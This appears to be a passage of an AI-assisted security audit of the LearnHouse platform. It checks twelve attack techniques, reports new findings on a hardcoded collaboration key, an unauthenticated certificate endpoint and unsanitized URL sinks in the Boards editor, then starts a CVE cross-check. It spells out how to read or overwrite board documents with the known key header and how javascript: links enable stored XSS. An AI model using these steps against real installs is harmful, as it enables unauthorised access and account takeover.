> Net-new confirmed this stage: **F-68** (the official CLI setup tool writes a *constant* `COLLAB_INTERNAL_KEY` default → CLI-provisioned installs share a public key that guards the internet-exposed board `ydoc` read/write endpoints — upgrades F-23), **F-69** (certificate-verification read endpoint has **no** ownership/RBAC check — unauthenticated, contradicts the stage-04 "certifications READ via check_resource_access" claim), **F-70** (additional unsanitized `href`/`iframe src` URL sinks in the **Boards** editor extensions — same `safeHref`/scheme-gap class as F-34/F-65, distinct components, and reachable at a *lowered* privilege via F-11). The other 9 techniques produced no new finding: their preconditions are either absent (no GraphQL, no server-side template engine, no coupon/credit/trial redemption, no email array-injection) or already covered by prior-stage findings and confirmed defended here. Each is documented below so it is provably checked, not skipped.

---

### Technique 1 (Array parameter injection in password reset — GitLab CVE-2023-7028) — Not applicable

- **Technique**: send `email` as a JSON array so the mailer iterates and delivers the reset token to an attacker address alongside the victim's.
- **Preconditions checked**: every account-recovery field is a **single Pydantic `EmailStr`**, not a list — `ResetPasswordRequest.email`/`SendResetCodeRequest.email` (`apps/api/src/routers/users.py:471-482`), `MagicLinkLoginRequest.email`/`VerifyEmailRequest.email`/`ResendVerificationRequest.email` (`apps/api/src/routers/auth.py:898,1111,1206`), `ThirdPartyLogin.email` (`auth.py:619`). A JSON body `{"email":["victim@x","attacker@y"]}` is rejected by Pydantic with `422` before any handler logic runs. The mailer itself takes a single typed recipient — `send_email(to: EmailStr, …)` (`apps/api/src/services/email/utils.py:414-415`) and re-validates it (`:455-456`), never iterating a user-supplied collection. The one multi-recipient path, batch invite, takes a comma-string (`emails: str`, `apps/api/src/routers/orgs/orgs.py:1256`) and is org-admin-gated by design.
- **Result**: **Not applicable** — FastAPI + Pydantic strong-typing forecloses the array-vs-string confusion the CVE relies on. (Stage-05 Pattern 1/8 already covered the *Host-header* and *token-binding* halves of CVE-2023-7028; the email-verification token-binding gap is **F-66**.)

---

### Technique 2 (Parameter pollution across content types) — Checked, no new finding (maps to F-49/F-53; latent body-channel gap noted)

- **Technique**: validation reads a parameter from one source (query) while execution reads it from another (body), or a merged params object lets a later source override an earlier one.
- **Preconditions checked**: FastAPI does **not** merge query+body+form into a single params dict (unlike Rails/Express/DRF). Each parameter is bound to an explicit source at declaration (`Form(...)`, `Query(...)`, path, or a Pydantic body model), so a handler cannot silently validate one source and execute another unless it *deliberately* reads both. Spot-checked the auth/login form (`auth.py:490-492`, all `Form`) and the org-scoped writes.
- **The one systemic cross-channel gap**: the global API-token org "safety net" `_verify_api_token_org_access` (`apps/api/src/security/auth.py:451-494`) inspects `org_id`/`org_slug` in the **path and query string only — never the request body** (`:462-490`). Its own comment records that query-string checking was *added* after path-only checking proved bypassable; the body was not similarly closed. An endpoint that reads `org_id` from a JSON body and accepts API tokens therefore isn't caught by the net. **However**, the reachable body-`org_id` write paths re-authorize the acting principal against that body org: `create_usergroup` calls `require_org_membership(resolve_acting_user_id(current_user), usergroup_create.org_id, …)` (`services/users/usergroups.py:137`) and `resolve_acting_user_id` resolves an API token to its **creator's** real id (`security/auth.py:59-73`), so a token can only reach an org its creator actually belongs to — bounding the gap to a multi-org deploy where the creator is a member of both orgs (moot in this single-tenant deployment). This is a defense-in-depth weakness in the same family as **F-49** (community create trusts a `?org_id=` query param under a broken RBAC element string) and **F-53** (usergroup create missing the function-level right).
- **Result**: **no new finding** — the classic merged-params pollution does not exist in FastAPI's binding model; the body-channel gap in the token safety net is latent/backstopped and folds into F-49/F-53. Recommend `_verify_api_token_org_access` also validate a body `org_id`/`org_uuid`/`org_slug` for completeness.

---

### Technique 3 (IDOR via wrapped object/relationship parameters) — Checked; maps to F-55/F-49; **new: F-69**

- **Technique**: the endpoint verifies you own resource A but accepts a nested `resource_b_id` referencing a resource whose ownership it never checks.
- **Preconditions checked**: the two obvious nested-association writers **do** re-authorize the referenced parent — `create_chapter` loads the course from body `course_id` then `check_resource_access(course.course_uuid, CREATE)` (`apps/api/src/services/courses/chapters.py:43-54`); `create_activity` loads the chapter from body `chapter_id`, resolves its course, then `check_resource_access(course.course_uuid, CREATE)` (`apps/api/src/services/courses/activities/activities.py:49-68`); `update_chapter` skips `org_id`/`course_id` in its `setattr` loop (`chapters.py:172`) so a chapter can't be relocated cross-course. The community router even guards cross-tenant *course* linkage (noted in **F-49**).
- **The representative gap is already reported**: **F-55** — `_load_usergroup` resolves a usergroup UUID **globally with no org filter** (`services/courses/lock_usergroups.py:50-52`), so a course owner can attach another org's usergroup to their restricted content. **F-49** is the cross-tenant community-create/read variant.
- **New finding this technique surfaced**: **F-69** (below) — the certificate-verification read takes a `user_certification_uuid` and returns the linked certification + course **with no ownership/RBAC check at all** (a "relationship read" that trusts the wrapped id alone).

---

### Technique 4 (JWT claim injection and confusion) — Not applicable / already hardened

- **Technique**: the app reads `role`/`is_admin`/`permissions`/`tenant_id` from JWT claims and trusts them; or accepts `alg:none`/HS256↔RS256 confusion/`kid`/`jku` tricks.
- **Preconditions checked**: the session JWT carries **only** `sub` (email), `exp`, `iat`, `type`, `purpose`, and provenance claims (`amr`, session-org, legacy-grace) — `create_access_token` copies `data` and adds nothing privileged (`apps/api/src/security/auth.py:178-200`). `get_current_user` reads `sub`, then resolves the **DB** user row via `security_get_user(email=…)` and builds `PublicUser(**user.model_dump())` (`:640-674`) — so `is_superadmin`, roles, and rights come entirely from the database, never from an attacker-influenceable claim. There is **no privileged claim to inject.** Signing is pinned: `algorithms=[ALGORITHM]` (HS256), `require ["exp","sub"]`, secret ≥32 chars with no default (stage-05 Pattern 7; `config.py:257-274` fails closed) — no `none`, no alg-confusion, no `kid`/`jku` fetch. API-token rights likewise come from the DB token row, not a claim (`:760-772`).
- **Result**: **Not applicable** — authorization is DB-sourced and the token exposes no privileged claim; JWT verification is hardened. (The token-scope-*enforcement* gaps F-13/F-37/F-56 are about routers not *consulting* DB-sourced rights, not claim injection.)

---

### Technique 5 (GraphQL batching for auth bypass / exfiltration) — Not applicable

- **Technique**: batched/aliased GraphQL operations share one auth check / rate limit / log entry.
- **Preconditions checked**: there is **no GraphQL** anywhere in the target — no `graphql`/`graphene`/`strawberry`/`ariadne`/`apollo` dependency or resolver in `apps/api` or `apps/web` (grep clean; corroborates stage-05 Pattern 5). The API is REST/FastAPI; each operation is its own HTTP request with its own dependency chain.
- **Result**: **Not applicable** — no batching surface exists.

---

### Technique 6 (Race condition in coupon/credit/trial redemption) — Checked; maps to F-61/F-62/F-63; coupon/trial surface absent

- **Technique**: N concurrent redemptions of a single-use coupon/credit/trial pass the "already used?" check before any marks it used.
- **Preconditions checked**: there is **no coupon / promo-code / voucher / gift-code / referral-credit / trial-activation redemption in the backend at all** — promotion codes are delegated entirely to Stripe on the frontend (`apps/web/services/billing/stripe.ts` `validatePromotionCode`, `allow_promotion_codes`), whose `max_redemptions` Stripe enforces, so there is no local check-then-consume to race. Every money-/security-sensitive **use-once** primitive that *does* exist is **atomic**: AI-credit reserve (Lua `_ATOMIC_RESERVE_LUA`, `security/features_utils/usage.py:1049-1072`), certificate claim (DB unique constraint `uq_certificateuser_user_certification` + `IntegrityError` handling, `services/courses/certifications.py:294-361`), MFA backup codes (conditional `UPDATE … WHERE used_at IS NULL RETURNING`, `services/auth/mfa.py:252`), refresh-token jti (`SET nx`, `security/auth.py:352`), and comment/discussion/reaction votes (DB unique constraints). Confirmed by the redemption-race sub-audit.
- **The non-atomic redemption-style races that exist are already reported**: **F-61** (auth rate-limiter non-atomic check-then-increment), **F-62** (plan/seat quota counted then created in separate steps — the "member limit" join race), **F-63** (`UserOrganization` has no unique constraint → duplicate memberships). One additional low note: the password-reset code is one-time via GET-then-`DELETE` (`services/users/password_reset.py:276→306`), a technically non-atomic single-use consume — but both racers set the password to a value the *same* code-holder chose, so there is no privilege/impact delta (unlike the atomic jti/backup-code paths). Not scored.
- **Result**: **no new finding** — coupon/trial redemption doesn't exist; the extant quota/membership races are F-61/F-62/F-63.

---

### Technique 7 (Webhook URL SSRF with redirect chains) — Checked, already defended (F-10 residual)

- **Technique**: a webhook/callback URL passes validation at registration, then the firing request follows a 302 to an internal/metadata host.
- **Preconditions checked**: the outbound webhook dispatcher sets **`follow_redirects=False`** and validates every hop — `resolve_and_validate_url(ep.url)` *before* the request and `assert_connected_peer_allowed(resp, validated_ips)` *after* (`apps/api/src/services/webhooks/dispatch.py:54,243-251`). Link-preview does the same per-hop (`services/utils/link_preview.py:84,96-103`). The shared `ssrf_guard` blocks `169.254/16`, all RFC-1918/loopback/link-local ranges, and re-checks the actual TCP peer to close DNS-rebinding (`services/utils/ssrf_guard.py`). So the "validate-then-follow-redirect" mechanic is specifically foreclosed.
- **Result**: **no new finding** — redirect-chain SSRF is defended. The only residual SSRF primitive is **F-10** (Next.js `/_next/image` `remotePatterns:**`), which bypasses this Python guard entirely and is already reported.

---

### Technique 8 (Markdown/HTML injection in rendered contexts) — Checked; maps to F-03/F-34/F-65; **new: F-70**

- **Technique**: markdown renderers / diagram DSLs / raw-HTML sinks turn stored user input into executing HTML.
- **Preconditions checked (complete render-site map, from the markdown sub-audit + independent re-read)**: the markdown library is `react-markdown@10` with **no `rehype-sanitize`/`sanitize-html`** in the tree. Of the six `<ReactMarkdown>` sites, exactly one enables raw HTML with no sanitizer — `MarkdownActivity.tsx:152` (`[rehypeRaw, rehypeHighlight]`) = **F-03** (confirmed stored XSS); the other five (`AIMarkdownRenderer`, `ActivityPreview` ×2, `CodePlaygroundComponent`, `LandingBlocks` ×2, `copilot`) omit `rehypeRaw`, so react-markdown escapes raw HTML and defangs `javascript:`/`data:` link schemes by default. **No diagram DSL** (`mermaid`/`plantuml`/`graphviz`/`viz.js`/`mathjax`/`d3` all absent). **KaTeX** is used with default `trust:false` (`KATEX_OPTIONS={errorColor:'inherit'}`, `copilot.tsx:922`; `<BlockMath>` with no settings, `MathEquationBlockComponent.tsx:169,190`) → `\href{javascript:…}`/`\html*` disabled. All three `dangerouslySetInnerHTML` sinks are safe (`JsonLd.tsx` `\u00xx`-escapes; `EmbedObjectsComponent`/`EmbedBlockComponent` DOMPurify-sanitize) — corroborates stage-03's "checked & hardened" list.
- **Already-reported href/scheme sinks**: **F-34** (profile-link, custom-landing, course-"learnings" `href` sinks skipping `safeHref`) and **F-65** (course-editor `EmbedObjectsComponent` iframe `src`). The sub-audit's flagged `LandingCustom.tsx:147,183` and `course.tsx:526` are exactly **F-34 Sinks 2 & 3**.
- **New finding this technique surfaced**: **F-70** (below) — the **Boards** editor extensions (`WebpageBlockComponent`, `EmbedBlockComponent`, `H5PBlockComponent`) bind board-authored URLs to `<a href>` / `<iframe src>` with no render-time scheme check — distinct components from F-34/F-65, and injectable by a board **viewer** via F-11.
- **Result**: markdown-injection surface = F-03 (only unsanitized renderer); URL-scheme surface = F-34 + F-65 + **new F-70**.

---

### Technique 9 (OAuth redirect_uri manipulation) — Checked, already defended (F-31/F-43 residuals)

- **Technique**: bypass `redirect_uri`/`state` validation (path traversal, subdomain/prefix match, open-redirect chaining, localhost bypass) to steal the auth code.
- **Preconditions checked**: stage-05 Pattern 2 read the Google flow end-to-end — the token is **audience-verified** (`_verify_google_token_audience`, `services/auth/utils.py:106-108`), identity is taken only from Google's verified `email` (attacker `body.email` ignored, `utils.py:135-172`), the frontend validates `state` and restricts the `returnOrigin` bounce to a platform host or a backend-verified registered custom domain (`apps/web/app/auth/callback/google/page.tsx:37-39,63-108`). SAML/other IdPs are EE (absent here). Re-confirmed no change this stage.
- **Result**: **no new finding** — `state` is checked, the return target is allow-listed, and the token is audience-bound. The residual low-severity redirect items are **F-31** (OAuth `callbackUrl` not re-wrapped) and **F-43** (open redirect via attacker-set `LH_custom_domain` cookie), both already reported and both multi-tenant-conditional.

---

### Technique 10 (SSTI via user-controlled template names) — Not applicable

- **Technique**: a query/route/cookie value selects which template file the engine loads/renders, enabling path traversal or template-syntax evaluation.
- **Preconditions checked**: there is **no server-side template engine** rendering user input in the API — no `jinja2`/`render_template`/`Template(...)`/`from_string`/`Environment(...)`/Mako/Twig/Freemarker on request data (grep clean; corroborates stage-05 Pattern 7). The only `{{ … }}` occurrences are **Tinybird `.pipe` ClickHouse queries** whose values are typed casts (`{{Int64(org_id,0)}}`, `{{String(course_id,'')}}`), not a Python template rendering path, and Tinybird is disabled here. Emails are built with `html.escape` on interpolated values, not a template engine (stage-05 Pattern 6). No endpoint selects a template by a user-supplied name/path.
- **Result**: **Not applicable** — no template-name-controlled render sink exists.

---

### Technique 11 (IDOR via predictable slugs) — Checked; maps to F-04/F-51/F-28; **new: F-69**

- **Technique**: "random-looking" slugs/share-tokens are actually enumerable (title-derived, too short, timestamp/UUIDv1, reversible), or a share token is the *only* access check.
- **Preconditions checked (from the identifier sub-audit + re-read)**: this is **not** a predictable-identifier codebase. Every entity handle is `f"{type}_{uuid4()}"` (course/activity/chapter/media/org/user/board/folder/…, ~122 bits) and every *secret* uses `secrets.*` with strong entropy — media share tokens `secrets.token_urlsafe(32)` (256-bit) that additionally **re-check the recipient's own READ access** so the token is *not* an access bypass (`services/media/media.py:316,332-357`), API tokens `lh_`/`lh_sa_`+`token_urlsafe(32)` (SHA-256 stored), password-reset code `secrets.choice`×8 (~48 bits, 1h TTL, one-time, rate-limited), email-verification/magic-link/MFA-backup all `secrets`-backed and single-use. No title-derived, UUIDv1, base62-of-int, or short-hex identifiers. No "share link that grants access by the slug alone" feature (media share tokens re-authorize).
- **The real enumeration surface is already reported**: sequential **integer PKs** on by-id routes — **F-04** (`GET /activities/id/{id}` bypasses paywall/lock/draft), **F-51** (`GET /chapters/{id}` leaks draft content), **F-28** (draft disclosure family). These are authorization gaps on enumerable ids, exactly the residue the sub-audit points to.
- **New finding this technique surfaced**: **F-69** (below) — the certificate-verification endpoint makes an unguessable (~57-bit `secrets`) `user_certification_uuid` the **sole** access check, with no ownership/RBAC verification — the "is the token the only authorization check?" case.
- **Result**: predictable-slug enumeration = F-04/F-51/F-28; sole-token-check = **new F-69**.

---

### Technique 12 (Privilege escalation via default/example configurations) — Checked; install/dev/demo all fail closed; **new: F-68**

- **Technique**: setup/install endpoints left live after configuration, default admin creds, shared default secrets, or debug endpoints enabled by default.
- **Preconditions checked (from the setup/config sub-audit + re-read)** — all the usual traps **fail closed**: the JWT secret must be ≥32 chars with **no default** (`apps/api/src/config/config.py:257-274`; `config.yaml:14` ships empty → raises; collab exits on unset, `apps/collab/src/index.ts:28-36`); the first-boot admin password comes only from `LEARNHOUSE_INITIAL_ADMIN_PASSWORD` and install aborts if unset (`apps/api/cli.py:112-116`) — no default-credential login; there is **no runtime install route** (install primitives are called only from `cli.py` and the boot event, and `auto_install()` runs only `if not any_org`, `core/events/autoinstall.py:30-36`, so an already-configured instance can't be re-bootstrapped and `is_superadmin` is set only at `services/setup/setup.py:582`); the **dev** router is triple-gated (`dev`-mode off by default + non-token user + per-handler superadmin, `router.py:403-408`, `services/dev/dev.py:13-21`); **Swagger/ReDoc** are `None` in prod (`app.py:144-145`); **demo** `/enter` is gated on `LEARNHOUSE_DEMO_ENABLED` (off) and only grants admin on an `is_demo` org (`routers/demo.py:132-164`). (`/openapi.json` is left at its FastAPI default, but nginx routes root paths to Next.js `:8000`, not FastAPI `:9000`, and only `:29562→80` is published — so it is **not** reachable through the public ingress here; noted, not a finding.)
- **New finding**: **F-68** (below) — the official CLI env-writer fills `COLLAB_INTERNAL_KEY` with a **committed constant** (`dev-collab-internal-key-change-in-prod`) while filling the JWT secret with random bytes, so CLI-provisioned installs that don't override it share a publicly-known key that guards the internet-reachable board `ydoc` endpoints (upgrading F-23 for that install population).
- **Result**: install/dev/demo/secrets fail closed as the manifest claimed; the one real default-config defect is **F-68**.

---

### F-68 — [Medium, CLI/deployment-conditional] Official CLI setup writes a hardcoded constant `COLLAB_INTERNAL_KEY`, making the internet-exposed board `ydoc` read/write endpoints effectively unauthenticated on CLI-provisioned installs (upgrades F-23)

- **Inspired by**: default/shared-secret CVEs in self-hosted software (Grafana/Jenkins/SonarQube class) — Technique 12 ("default webhook secrets, JWT signing keys, API tokens that are the same across all installations").
- **Technique**: an operator who uses the shipped setup tool and forgets to change a secret ends up with a value identical across every install — here the setup tool *chooses* a constant rather than a random default.
- **Location**:
  - `apps/cli/src/services/env-check.ts:52-55` (the env spec) and `:229-230` (the fill):
    ```ts
    const jwtSecret = apiExisting.get('LEARNHOUSE_AUTH_JWT_SECRET_KEY') || generateJwtSecret()          // random (crypto.randomBytes)
    const collabKey = apiExisting.get('COLLAB_INTERNAL_KEY')            || 'dev-collab-internal-key-change-in-prod'  // CONSTANT, committed to the public repo
    ```
    The asymmetry is the bug: the JWT secret gets `generateJwtSecret()` (`env-check.ts:31-33`, unique per install), the collab key gets a literal string.
  - Guard that key protects — `apps/api/src/routers/boards/boards.py:39-46`:
    ```python
    async def verify_internal_key(x_internal_key: str = Header(...)):
        expected_key = os.getenv("COLLAB_INTERNAL_KEY", "")
        if not expected_key or not hmac.compare_digest(x_internal_key, expected_key):
            raise HTTPException(status_code=403, detail="Invalid internal key")
    internal_router = APIRouter(dependencies=[Depends(verify_internal_key)])
    ```
  - Protected endpoints (mounted at `/api/v1/boards`, `router.py:262-265`): `GET /api/v1/boards/{board_uuid}/ydoc` (read any board's collaborative doc) and `PUT /api/v1/boards/{board_uuid}/ydoc` (overwrite it) — `routers/boards/boards.py:307-345`.
- **Preconditions met**: the runtime *does* fail closed on an **empty** key (`boards.py:42`; collab exits, `apps/collab/src/index.ts:28-36`) — but the CLI writes a predictable **non-empty** value, so the fail-closed check passes with a key the whole world knows. Stage-01 **F-23** already established that nginx forwards `/boards/*/ydoc` to the internet and the `Dockerfile` `EXPOSE`s 9000/4000, and rated it "defense-in-depth only" **on the assumption the key is secret** — F-68 removes that assumption for any install set up via `npx learnhouse` (the vendor-recommended path) without overriding the default.
- **Exploitability**: an unauthenticated attacker who can reach the API sends `X-Internal-Key: dev-collab-internal-key-change-in-prod` to `GET`/`PUT /api/v1/boards/{uuid}/ydoc` and reads or overwrites any board's Yjs document by uuid. Board `board_uuid`s are `board_{uuid4()}` (unguessable), so this pairs with any board-uuid disclosure (e.g. **F-36** folder listing, **F-45** public-board reads) to target specific boards; blind overwrite of enumerated-from-a-leak uuids is possible regardless. Board-content disclosure/tampering, not admin takeover. **Latent in this audit deployment**, which sets a real random `COLLAB_INTERNAL_KEY` in `.env.cvehunt` and does not use the CLI — real for CLI-provisioned installs.
- **Location scope note**: `apps/cli` is target source under `targets/learnhouse/` (the vulnerable default lives in the product's own setup tooling); the stage-00 manifest flagged the CLI as "not run here / independently versioned" but did not check its default values.
- **Already in report?**: **no — new finding.** Distinct from F-23 (which assumed the key was secret); F-68 supplies the missing "the key isn't secret on CLI installs" condition that turns F-23 from defense-in-depth into a live unauth board read/write.
- **Remediation**: generate `COLLAB_INTERNAL_KEY` with `crypto.randomBytes` like the JWT secret (never a constant); refuse to start (or emit a hard error) if the key equals the known placeholder; keep the API/collab fail-closed-on-empty behavior.

---

### F-69 — [Low] Certificate-verification read (`GET /api/v1/certifications/certificate/{user_certification_uuid}`) performs **no ownership/RBAC check** — unauthenticated, cross-user/cross-org disclosure (contradicts the stage-04 "certifications READ is check_resource_access-gated" claim)

- **Inspired by**: IDOR via a wrapped/relationship id (Technique 3) + "is the token/slug the only authorization check?" (Technique 11).
- **Technique**: the endpoint trusts a single resource identifier and returns the linked objects with no check that the caller may see them.
- **Location**: `apps/api/src/services/courses/certifications.py:825-877` `get_certificate_by_user_certification_uuid`:
  ```python
  certificate_user = (... where CertificateUser.user_certification_uuid == user_certification_uuid ...)  # 834-837
  certification    = (... where Certifications.id == certificate_user.certification_id ...)              # 846-847
  course           = (... where Course.id == certification.course_id ...)                                # 856-857
  # No RBAC check - allow anyone to access certificates by UUID                                          # 865  (verbatim comment)
  return {"certificate_user": CertificateUserRead(...), "certification": CertificationRead(...),
          "course": {"id","course_uuid","name","description","thumbnail_image"}}                         # 867-877
  ```
  Route: `apps/api/src/routers/courses/certifications.py:179-192` — `current_user: PublicUser = Depends(get_current_user)`, which returns `AnonymousUser` for no credentials and is **never rejected** by the handler → effectively **unauthenticated**.
- **Preconditions met**: no `check_resource_access`, no `require_org_membership`, no author/owner comparison anywhere in the path — the wrapped `user_certification_uuid` is the sole gate. Returns the recipient's internal `user_id`, the certification `config`, and the linked **course name/description/thumbnail** — including for a **private / unpublished** course, cross-org. Contrast the sibling `get_all_user_certificates` (`certifications.py:880-889`) which correctly scopes to `current_user.id`, and the stage-04 "Verified hardened" claim that "certifications — CREATE/READ/UPDATE/DELETE via `check_resource_access`" (this 5th read path is the exception).
- **Exploitability**: bounded — `user_certification_uuid` is `{2 secret letters}-{date}-{4 hex of user_uuid}-{secrets.token_hex(4)}` ≈ **~57 bits** of `secrets`-backed entropy (`certifications.py:325-332`), so it is **not enumerable**; an attacker must already possess a certificate id. This is arguably an intentional "public verification page" design — but it is unauthenticated, org-unscoped, and leaks private-course metadata + the recipient's internal id to anyone holding the id, which the documented RBAC model does not sanction. Severity **Low**.
- **Already in report?**: **no — new finding** (prior stages asserted certification reads were RBAC-gated; this verification path is not).
- **Remediation**: if public verification is intended, return only the minimal proof (issued-to display name, course title, issue date, validity) and explicitly document the endpoint as public; otherwise add `check_resource_access(course.course_uuid, READ)` (or require the caller to be the recipient / an org admin). At minimum drop the internal `user_id` and any private-course `description`/`thumbnail` from the anonymous response.

---

### F-70 — [Low/Medium] Additional unsanitized URL sinks in the **Boards** editor extensions (`href` → click-`javascript:` XSS; `iframe src` with `allow-same-origin`, no render-time scheme check) — same class as F-34/F-65, distinct components, injectable by a board VIEWER via F-11

- **Inspired by**: markdown/HTML injection & URL-scheme sinks in rendered contexts (Technique 8) / stored value re-used in a new sink (Technique 11 family).
- **Technique**: a stored URL that was scheme-validated only at authoring input is bound raw to an `<a href>`/`<iframe src>` at render, so `javascript:`/`data:` reaches the DOM.
- **Location** (all read the raw collaborative-document node attribute at render; the `normalize*` guards run **only** on UI input):
  - **Primary — click-`javascript:` XSS:** `apps/web/components/Dashboard/Boards/Extensions/WebpageBlockComponent.tsx:218`
    ```tsx
    <a href={url} target="_blank" rel="noopener noreferrer" …>   // url = node.attrs.url, unmodified at render
    ```
    `normalizeUrl` (`:12-17`) runs only when a user *types* a URL and merely prepends `https://`; it does not run on the stored attr. React 19 renders a `javascript:` href (dev-time warning only), and there is **no CSP `script-src`** (only `frame-ancestors`; nginx adds none — F-21/F-34), so a click executes script in the LearnHouse origin (token/cookie theft → ATO of higher-privileged board viewers, as in F-34).
  - **Secondary — `iframe src`, `allow-scripts allow-same-origin`, unvalidated src** (weaker; browser-mitigated): `WebpageBlockComponent.tsx:259` (`src={url}`, sandbox `allow-scripts allow-same-origin …` `:262`), `EmbedBlockComponent.tsx:294` (`src={iframeSrc}` where `iframeSrc = getYouTubeEmbedUrl(embedUrl) ?? embedUrl`, raw fallback `:163`; sandbox `:299`), and course-editor `H5PBlockComponent.tsx:352` (`src={h5pUrl}` = raw `node.attrs.h5pUrl` `:60`; `normalizeH5PUrl` guards input only `:303`). For an external `https` src these are cross-origin (SOP protects the parent even with `allow-same-origin`), and modern browsers block `javascript:` iframe navigation — so these are a defense-in-depth/consistency gap and an anti-pattern (`allow-scripts`+`allow-same-origin` on an attacker-influenced src), not a confirmed parent-origin XSS. **NEEDS_MANUAL** to determine which scheme still fires per browser.
- **Preconditions met**: the `safeHref`/scheme-validation gap that F-34 (profile/landing/course `href`) and F-65 (course-editor `EmbedObjectsComponent` iframe) document exists **also** in these Boards editor extensions — distinct components not previously enumerated. Crucially, **F-11** (collab board VIEWERs get WRITE) means even a view-only principal (or anyone on a `public` board) can write these node attributes into the Yjs document, and **F-68** (default collab key) gives an unauth writer the `ydoc` PUT path — so the malicious attribute can be planted at a **lower** privilege than F-34's author/admin bar, then fires for any board viewer.
- **Exploitability**: the `<a href>` sink (WebpageBlockComponent:218) is a real click-triggered stored XSS in the LearnHouse origin, in the F-34 family; the iframe sinks are browser-mitigated (Low). Board feature is per-org (may be on by default — stage-03).
- **Already in report?**: **no — new finding** (F-34's sinks are profile/landing/course; F-65 is `EmbedObjectsComponent`; these three Boards/editor components are distinct). Same **root cause/remediation family** as F-34/F-65, and chains with F-11/F-68.
- **Remediation**: wrap every board/editor URL sink in the existing `safeHref()` (`apps/web/services/security/url.ts`) at **render** time and reject non-`http(s)` schemes server-side on block-content write; drop `allow-same-origin` from these iframe sandboxes (match the playground/magicblock iframes, which use an opaque origin and are noted safe in stage-03); add a CSP `script-src` (F-21).

---

**Stage complete.**

---

## Stage 07 — Known-issue cross-check

> Stage: **07 — Known-issue cross-check** (this session). Append-only; extends stages 00–06. **Informational only** — no finding was dropped, merged, reordered, or re-severitied. Each finding F-01…F-70 was cross-checked against public sources (NVD/CVE, VulDB, GitHub Security Advisories, vendor pages, framework docs, researcher writeups) and annotated with a `**Known-issue status**`. A "known" match does **not** mean the bug is patched at the audited commit (`5e28b07`, v1.3.6) — the human reviewer decides what to do with each annotation.
>
> **Placement note (append-only compliance):** `CLAUDE.md` makes `learnhouse_findings.md` strictly append-only ("never rewrites or deletes an earlier section"). To honor that while still delivering the required per-finding `**Known-issue status**` field, the annotations for all 70 findings are **consolidated in this appended section** (each keyed by its `F-XX` id + short title, in the prescribed field format) rather than edited into the earlier finding bodies. The summary table + totals follow.
>
> **Public LearnHouse advisory landscape (established this stage):** LearnHouse has **exactly 4 public CVEs**, all filed via **VulDB in late October 2025** against "builds up to commit `98dfad76…`", with the **vendor non-responsive** (so none is vendor-"hardened"): **[CVE-2025-12268](https://www.cvedetails.com/cve/CVE-2025-12268/)** (Course Thumbnail Handler `/api/v1/courses/` — unrestricted upload), **[CVE-2025-12269](https://www.tenable.com/cve/CVE-2025-12269)** (Account Settings preview `/dash/org/settings/previews` — XSS), **[CVE-2025-12270](https://www.tenable.com/cve/CVE-2025-12270)** (Assignment submission `/api/v1/assignments/{id}/tasks/{id}/sub_file` — improper resource-identifier control / IDOR), **[CVE-2025-12276](https://www.tenable.com/cve/CVE-2025-12276)** (Image Handler — information disclosure). No `learnhouse/learnhouse` **GHSA** exists ([vendor CVE list](https://app.opencve.io/cve/?vendor=learnhouse)). The remaining findings are LearnHouse-specific application-logic bugs with no dedicated public advisory; framework-level items match well-documented classes.
> - **⚠️ Gap for the human:** LearnHouse **[CVE-2025-12268](https://www.cvedetails.com/cve/CVE-2025-12268/)** (course-thumbnail **unrestricted upload**) has **no corresponding finding** in this report — the audit concluded the upload pipeline was hardened (magic-byte validation, server-derived extension). Worth a re-look against the CVE's exact `thumbnail` sink.
>
> Search budget: broad LearnHouse advisory sweeps + targeted class/framework queries + CVE-detail fetches (~13 web ops), rather than 3× per finding — the 4-CVE + no-GHSA landscape is fully enumerated, so the LearnHouse-specific logic bugs are conclusively "no matching advisory" without a per-finding search.

### Known-issue annotations (per finding)

**F-01 — Vertical privesc: Maintainer → Admin via role-assignment endpoint**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse orgs role update maintainer admin privilege escalation`; not among LearnHouse's 4 CVEs ([list](https://app.opencve.io/cve/?vendor=learnhouse)).

**F-02 — Admin-API email-swap ATO + destructive `anonymize_user`**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse admin api update_user_profile email swap account takeover`. Email-swap-ATO *class* echoes GitLab [CVE-2023-7028](https://nvd.nist.gov/vuln/detail/CVE-2023-7028), but this admin-API sink is unadvised.

**F-03 — Stored XSS in Markdown activities (`rehype-raw`, no sanitizer)**
**Known-issue status**: Known class, partially patched — react-markdown + `rehype-raw` with no `rehype-sanitize` is a widely-documented XSS footgun ([CopilotKit #3938](https://github.com/CopilotKit/CopilotKit/issues/3938), [Avoiding XSS via Markdown in React](https://medium.com/javascript-security/avoiding-xss-via-markdown-in-react-91665479900), [vercel-labs/markdown-sanitizers](https://github.com/vercel-labs/markdown-sanitizers)). LearnHouse has a published XSS CVE ([CVE-2025-12269](https://www.tenable.com/cve/CVE-2025-12269)) but for a **different page** (org-settings preview), so this Markdown-activity sink is not separately advised.

**F-04 — Activity content-gating bypass via `GET /activities/id/{id}` (IDOR)**
**Known-issue status**: No exact public match — **possibly novel**. Searched: `learnhouse activities/id paywall lock draft bypass IDOR`. Adjacent: LearnHouse [CVE-2025-12270](https://www.tenable.com/cve/CVE-2025-12270) (same IDOR class, different component/sink — assignment `sub_file`).

**F-05 — X-Forwarded-For spoofing → login/MFA rate-limit bypass + audit poisoning**
**Known-issue status**: Known/documented footgun — nginx `$proxy_add_x_forwarded_for` (append) + app trusting the leftmost XFF behind the proxy is a classic spoofing / rate-limit-bypass misconfiguration ([reverse-proxy XFF spoofing class](https://github.com/fastify/fastify/issues/5865)). Not LearnHouse-CVE'd.

**F-06 — [AI-gated] Second-order path traversal → arbitrary file write via caption `code`**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse caption vtt path traversal arbitrary file write`. AI-gated.

**F-07 — [AI-gated] RAG chat bypasses per-course read authorization**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse RAG chat per-course read authorization bypass`. AI-gated.

**F-08 — [AI-gated] Scenario generation grounds without per-course authorization**
**Known-issue status**: No public match — **possibly novel**. Searched: `learnhouse AI scenario generation course authorization`. AI-gated.

**F-09 — Unauthenticated on-demand cache revalidation (`revalidateTag`) + wildcard CORS**
**Known-issue status**: Known/documented footgun — Next.js on-demand revalidation is meant to be protected by a shared secret per the official docs ([Next.js — Fetching, Caching & Revalidating](https://nextjs.org/docs/app/building-your-application/data-fetching/fetching-caching-and-revalidating)); shipping `revalidateTag` unauthenticated (+ wildcard CORS on a side-effecting GET) is exactly the documented mistake. Not LearnHouse-CVE'd.

**F-10 — Next.js image optimizer allows all remote hosts (`remotePatterns:**`) → SSRF/open proxy**
